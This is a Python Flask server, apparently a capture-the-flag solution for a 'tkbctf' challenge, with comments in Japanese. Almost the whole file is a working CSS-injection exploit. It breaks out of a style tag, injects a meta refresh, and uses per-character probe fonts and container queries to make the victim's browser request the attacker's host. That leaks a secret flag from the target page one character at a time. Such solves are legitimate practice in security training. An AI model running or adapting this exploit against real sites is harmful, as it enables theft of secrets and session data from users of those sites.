from flask import Flask, request, redirect
import urllib.parse
import sys
import os

app = Flask(__name__)

# ==========================================
MY_URL = "https://あなたのRenderのURL.onrender.com"
TARGET_URL = "http://web:3000"
CHARSET = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789_}"
KNOWN_FLAG = "tkbctf{"
# ==========================================

@app.route('/s')
def start():
    global KNOWN_FLAG
    KNOWN_FLAG = "tkbctf{"
    print("[*] Attack Started!", file=sys.stderr)
    return """<script>setTimeout(() => { window.location.href = '/n'; }, 500);</script>"""

@app.route('/n')
def next_char():
    global KNOWN_FLAG
    if KNOWN_FLAG.endswith("}"):
        print(f"Attack Finished! Flag: {KNOWN_FLAG}")
        return f"<h1>Attack Finished!</h1><p>Flag: {KNOWN_FLAG}</p>"

    current_pos = len(KNOWN_FLAG) # 例: tkbctf{ なら 7
    print(f"[*] Trying pos {current_pos+1} (Current Flag: {KNOWN_FLAG})", file=sys.stderr)

    css_rules = []
    base_url = MY_URL.replace("https:", "").replace("http:", "") 
    
    # 全文字に対して、その文字だけを巨大化させるプローブ（地雷）フォントを定義
    for i, char in enumerate(CHARSET):
        safe_char = urllib.parse.quote(char)
        hex_code = hex(ord(char))[2:].upper() # 文字のUnicode（例: a -> 61）
        
        # unicode-rangeで特定の文字だけを狙い撃ちし、size-adjustで高さを100倍に爆発させる
        css_rules.append(f"""
        @font-face {{
            font-family: 'probe_{i}';
            src: local('monospace');
            unicode-range: U+{hex_code};
            size-adjust: 10000%; 
        }}
        @container (max-width: 800px) {{
            body {{ background-image: url({base_url}/l?c={safe_char}&p={current_pos}) !important; }}
        }}
        """)
        
    css_payload = "".join(css_rules)

    # 検知用の魔法のCSS
    # ※等幅フォント(monospace)を使うことで、文字幅を固定し改行位置を安定させます
    # font-size: 20px の場合、1文字+スペースで約12px。current_pos分を計算して1行目に収める。
    width_px = (current_pos + 1) * 25 # ここの数値は環境により微調整が必要かも

    magic_css = f"""
    {css_payload}
    html {{
        container-type: inline-size;
        height: 100vh;
        overflow-y: auto; /* 爆発したら縦スクロールバーを出す */
        overflow-x: hidden;
    }}
    body::before {{
        content: var(--flag);
        display: block;
        font-family: monospace;
        font-size: 20px;
        white-space: pre-wrap;
        word-break: normal;
        width: {width_px}px; /* 未知の1文字までを1行目に、残りを2行目に追い出す！ */
    }}
    body::first-line {{
        /* 1行目にだけ地雷フォントを適用！ */
        font-family: { ", ".join([f"'probe_{i}'" for i in range(len(CHARSET))]) }, monospace;
    }}
    body {{
        display: none;
    }}
    """

    # sep=%20 (半角スペース) でフラグを単語に分割する！
    sep_space = " "
    
    # setTimeoutによる1.5秒間隔のPing-Pongループ
    css_with_meta = f"""</style><meta http-equiv="refresh" content="1.5;url={MY_URL}/n"><style>{magic_css}"""

    params = urllib.parse.urlencode({'css': css_with_meta, 'sep': sep_space})
    exploit_url = f"{TARGET_URL}/?{params}"
    
    return redirect(exploit_url)

@app.route('/l')
def leak():
    global KNOWN_FLAG
    char = request.args.get('c')
    pos = request.args.get('p', type=int)

    if char and pos == len(KNOWN_FLAG):
        KNOWN_FLAG += char
        print(f"[+] BOOM! Leaked: {KNOWN_FLAG}", file=sys.stderr)

    return b'GIF89a\x01\x00\x01\x00\x80\x00\x00\xff\xff\xff\x00\x00\x00!\xf9\x04\x01\x00\x00\x00\x00,\x00\x00\x00\x00\x01\x00\x01\x00\x00\x02\x02D\x01\x00;', 200, {'Content-Type': 'image/gif'}

if __name__ == '__main__':
    port = int(os.environ.get("PORT", 10000))
    app.run(host='0.0.0.0', port=port)